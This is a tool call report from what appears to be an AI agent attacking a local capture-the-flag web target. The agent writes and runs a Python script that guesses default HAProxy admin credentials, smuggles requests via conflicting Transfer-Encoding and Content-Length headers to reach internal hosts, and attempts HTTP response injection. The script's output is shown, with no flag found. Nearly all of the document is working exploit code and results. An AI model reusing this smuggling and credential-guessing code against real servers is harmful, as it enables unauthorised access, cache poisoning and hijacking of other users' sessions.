# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Task**: 1-7
- **Identifier**: haproxy_stats_and_response_inj
- **Call ID**: 3JFwakPGko4oIcyL5gyFcLIWBa5

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
command: |-
    cat > /tmp/haproxy_stats_inject.py << 'PYEOF'
    import socket, re, time

    TARGET = ("127.0.0.1", 32852)

    def send_raw(req_bytes, timeout=5):
        try:
            s = socket.create_connection(TARGET, timeout=3)
            s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            s.sendall(req_bytes)
            s.settimeout(timeout)
            data = b""
            try:
                while True:
                    c = s.recv(8192)
                    if not c: break
                    data += c
            except: pass
            s.close()
            return data.decode("latin-1", errors="replace")
        except Exception as e:
            return f"ERROR: {e}"

    def login():
        body = b"username=test&password=test"
        req = b"POST /login HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: " + str(len(body)).encode() + b"\r\nConnection: close\r\n\r\n" + body
        s = socket.create_connection(TARGET, timeout=5)
        s.sendall(req)
        s.settimeout(4)
        data = b""
        try:
            while True:
                c = s.recv(4096)
                if not c: break
                data += c
        except: pass
        s.close()
        m = re.search(rb"Set-Cookie:\s*(session=[^;]+)", data)
        return m.group(1).decode() if m else None

    def analyze(resp, label):
        if not resp or resp.startswith("ERROR"):
            print(f"[{label}] {resp[:80]}"); return
        lines = resp.split("\r\n")
        status = lines[0] if lines else "?"
        cl = re.search(r"Content-Length:\s*(\d+)", resp)
        clv = cl.group(1) if cl else "?"
        flags = re.findall(r"(?:flag|FLAG|ctf|CTF)\{[^}]+\}", resp)
        xh = [l for l in lines[1:] if l.upper().startswith("X-")]
        print(f"[{label}] {status} CL={clv} X-headers={xh[:3]}")
        if flags:
            print(f"  [!!!] FLAG: {flags}")
            return resp
        # Show body preview for non-standard responses
        body_idx = resp.find("\r\n\r\n")
        if body_idx > 0:
            body = resp[body_idx+4:body_idx+500]
            if clv not in ("3090","3170","220780","207","153","167","199","228","4115","5293","7764","734"):
                print(f"  body[:300]={body[:300].replace(chr(13),'')}")
        return resp

    print("=== HAProxy Stats/Admin Endpoint Probes ===\n")

    # Test 1: Common HAProxy stats endpoints
    print("--- HAProxy stats/admin paths ---")
    for path in ["/stats","/admin","/haproxy?stats","/status","/lbstatus","/manage/haproxy","/proxy-stats","/haproxy_stats"]:
        resp = send_raw(f"GET {path} HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nConnection: close\r\n\r\n".encode())
        analyze(resp, f"path_{path.strip('/')}")

    # Test 2: HAProxy stats with auth
    print("\n--- HAProxy stats with Basic auth ---")
    import base64
    for creds in [("admin","admin"),("admin","password"),("stats","stats")]:
        auth = base64.b64encode(f"{creds[0]}:{creds[1]}".encode()).decode()
        resp = send_raw(f"GET /stats HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nAuthorization: Basic {auth}\r\nConnection: close\r\n\r\n".encode())
        analyze(resp, f"stats_auth_{creds[0]}_{creds[1]}")

    # Test 3: Try accessing internal HAProxy port through smuggling
    # The internal call goes to 172.18.0.5:8001. What if we smuggle a request that makes
    # the backend connect to HAProxy's own admin socket?
    print("\n--- Smuggle to internal HAProxy stats ---")
    cookie = login()
    print(f"Cookie: {cookie[:40]}..." if cookie else "NO COOKIE")

    # Test 4: Try smuggling GET /stats Host: internal.router (might hit HAProxy's own stats)
    def smuggle_get_with_host(path, cookie_val, host_val):
        s = socket.create_connection(TARGET, timeout=5)
        s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        sm = f"GET {path} HTTP/1.1\r\nHost: {host_val}\r\nConnection: close\r\n\r\n".encode()
        outer_body = b"0\r\n\r\n" + sm
        orq = b"POST / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nTransfer-Encoding: chunked\r\nContent-Length: " + str(len(outer_body)).encode() + b"\r\nConnection: keep-alive\r\n\r\n" + outer_body
        s.sendall(orq)
        time.sleep(0.5)
        s.sendall(b"GET /login HTTP/1.1\r\nHost: 127.0.0.1:32852\r\n\r\n")
        s.settimeout(6)
        data = b""
        try:
            while True:
                c = s.recv(8192)
                if not c: break
                data += c
        except: pass
        s.close()
        return data.decode("latin-1", errors="replace")

    # Smuggle with Host: internal.router to /stats
    resp = smuggle_get_with_host("/stats", cookie, "internal.router")
    sts = re.findall(r"HTTP/1\.[01] \d+[^\r\n]*", resp)
    cls = re.findall(r"Content-Length:\s*(\d+)", resp)
    print(f"smuggle /stats Host:internal.router → statuses={sts} CLs={cls}")
    flags = re.findall(r"(?:flag|FLAG|ctf|CTF)\{[^}]+\}", resp)
    if flags: print(f"  [!!!] FLAG: {flags}")
    # Show 734-byte or new responses
    for part in resp.split("HTTP/1.1 ")[1:]:
        hdr_end = part.find("\r\n\r\n")
        if hdr_end < 0: continue
        cl_m = re.search(r"Content-Length:\s*(\d+)", part[:hdr_end])
        if cl_m and cl_m.group(1) not in ("153","3090","3170","167","199","228"):
            body = part[hdr_end+4:hdr_end+404]
            print(f"  NEW resp CL={cl_m.group(1)}: {body[:200]}")

    # Test 5: Smuggle GET / with Host: haproxy or Host: localhost:8001
    resp2 = smuggle_get_with_host("/", cookie, "haproxy")
    sts2 = re.findall(r"HTTP/1\.[01] \d+[^\r\n]*", resp2)
    cls2 = re.findall(r"Content-Length:\s*(\d+)", resp2)
    print(f"smuggle / Host:haproxy → statuses={sts2} CLs={cls2}")

    # Test 6: Check if HAProxy error pages reflect the Host header in their output
    # CVE-2020-11103: HAProxy error pages may include server name/header info
    print("\n--- HAProxy error page content analysis ---")
    # Trigger HAProxy's own error by connecting but sending garbage after initial response
    s = socket.create_connection(TARGET, timeout=3)
    s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    # Send a valid-looking HTTP request but with absurd Host
    s.sendall(b"GET / HTTP/1.1\r\nHost: A"*2000 + b"\r\n\r\n")
    s.settimeout(3)
    data = b""
    try:
        while True:
            c = s.recv(8192)
            if not c: break
            data += c
    except: pass
    s.close()
    resp3 = data.decode("latin-1", errors="replace")
    if resp3:
        lines3 = resp3.split("\r\n")
        print(f"  huge_host response: {lines3[0]}")
        cl3 = re.search(r"Content-Length:\s*(\d+)", resp3)
        print(f"  CL={cl3.group(1) if cl3 else '?'}")
        # Check if 'A' appears in response (Host reflection)
        a_count = resp3.count("AAAA")
        print(f"  'AAAA' occurrences in response: {a_count}")
        if a_count > 10:
            print(f"  [!!!] Host header reflected massively in response!")
            body_idx = resp3.find("\r\n\r\n")
            if body_idx > 0:
                print(f"  body_sample: {resp3[body_idx+4:body_idx+200]}")
                flags = re.findall(r"(?:flag|FLAG|ctf|CTF)\{[^}]+\}", resp3[body_idx:])
                if flags: print(f"  FLAG: {flags}")

    # Test 7: Try HTTP/1.0 (might bypass some mitmproxy checks, trigger HAProxy differently)
    print("\n--- HTTP/1.0 probes ---")
    for path in ["/stats","/admin","/devices/wifi_chipset/status"]:
        resp4 = send_raw(f"GET {path} HTTP/1.0\r\n\r\n".encode(), timeout=4)
        analyze(resp4, f"h10_{path.strip('/')}")

    # Test 8: Try smuggling with a POST body that looks like an HTTP response (response injection)
    print("\n--- Response injection via smuggling ---")
    # What if we smuggle bytes that look like a complete HTTP response?
    # If HAProxy reads the backend connection and sees response-like bytes in the buffer...
    s = socket.create_connection(TARGET, timeout=5)
    s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    fake_resp = b"HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nX-HRS-Proof: injected\r\nContent-Length: 23\r\n\r\n<h1>HRS_INJECTED</h1>"
    smug = b"POST /login HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nContent-Length: " + str(len(fake_resp)).encode() + b"\r\nConnection: close\r\n\r\n" + fake_resp
    outer_body = b"0\r\n\r\n" + smug
    orq = b"GET / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nTransfer-Encoding: chunked\r\nContent-Length: " + str(len(outer_body)).encode() + b"\r\nConnection: keep-alive\r\n\r\n" + outer_body
    s.sendall(orq)
    time.sleep(0.5)
    s.sendall(b"GET /login HTTP/1.1\r\nHost: 127.0.0.1:32852\r\n\r\n")
    s.settimeout(5)
    data5 = b""
    try:
        while True:
            c = s.recv(8192)
            if not c: break
            data5 += c
    except: pass
    s.close()
    resp5 = data5.decode("latin-1", errors="replace")
    sts5 = re.findall(r"HTTP/1\.[01] \d+[^\r\n]*", resp5)
    xhdr = re.findall(r"X-HRS-Proof:.*", resp5)
    print(f"  statuses={sts5}")
    print(f"  X-HRS-Proof found: {bool(xhdr)}")
    if xhdr: print(f"  {xhdr}")
    if "HRS_INJECTED" in resp5: print("  [!!!] INJECTED BODY FOUND!")
    flags5 = re.findall(r"(?:flag|FLAG|ctf|CTF)\{[^}]+\}", resp5)
    if flags5: print(f"  [!!!] FLAG: {flags5}")

    print("\n=== Done ===")
    PYEOF
    python3 /tmp/haproxy_stats_inject.py
shell: ""
timeout: 25
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 25 seconds timeout
[info] Bash binary: bash
[info] Script file: /home/djx/yakit-projects/temp/ai_bash_script_766953423.sh
[info] Stdout(stream):
=== HAProxy Stats/Admin Endpoint Probes ===

--- HAProxy stats/admin paths ---
[path_stats] HTTP/1.1 404 NOT FOUND CL=207 X-headers=[]
[path_admin] HTTP/1.1 404 NOT FOUND CL=207 X-headers=[]
[path_haproxy?stats] HTTP/1.1 404 NOT FOUND CL=207 X-headers=[]
[path_status] HTTP/1.1 404 NOT FOUND CL=207 X-headers=[]
[path_lbstatus] HTTP/1.1 404 NOT FOUND CL=207 X-headers=[]
[path_manage/haproxy] HTTP/1.1 404 NOT FOUND CL=207 X-headers=[]
[path_proxy-stats] HTTP/1.1 404 NOT FOUND CL=207 X-headers=[]
[path_haproxy_stats] HTTP/1.1 404 NOT FOUND CL=207 X-headers=[]

--- HAProxy stats with Basic auth ---
[stats_auth_admin_admin] HTTP/1.1 404 NOT FOUND CL=207 X-headers=[]
[stats_auth_admin_password] HTTP/1.1 404 NOT FOUND CL=207 X-headers=[]
[stats_auth_stats_stats] HTTP/1.1 404 NOT FOUND CL=207 X-headers=[]

--- Smuggle to internal HAProxy stats ---
Cookie: session=ZHc2zCiCM1opxxlx3qfYqvIYIPIqX0J_...
smuggle /stats Host:internal.router → statuses=['HTTP/1.1 405 METHOD NOT ALLOWED', 'HTTP/1.1 404 NOT FOUND'] CLs=['153', '207']
  NEW resp CL=207: <!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try agai
smuggle / Host:haproxy → statuses=['HTTP/1.1 405 METHOD NOT ALLOWED', 'HTTP/1.1 302 FOUND'] CLs=['153', '199']

--- HAProxy error page content analysis ---
  huge_host response: HTTP/1.1 302 FOUND
  CL=199
  'AAAA' occurrences in response: 0

--- HTTP/1.0 probes ---
[h10_stats] HTTP/1.1 404 NOT FOUND CL=207 X-headers=[]
[h10_admin] HTTP/1.1 404 NOT FOUND CL=207 X-headers=[]
[h10_devices/wifi_chipset/status] HTTP/1.1 404 NOT FOUND CL=207 X-headers=[]

--- Response injection via smuggling ---
  statuses=['HTTP/1.1 302 FOUND', 'HTTP/1.1 400 BAD REQUEST']
  X-HRS-Proof found: False

=== Done ===

[info] Execution completed in 5s
``````````

## STDERR

(empty)
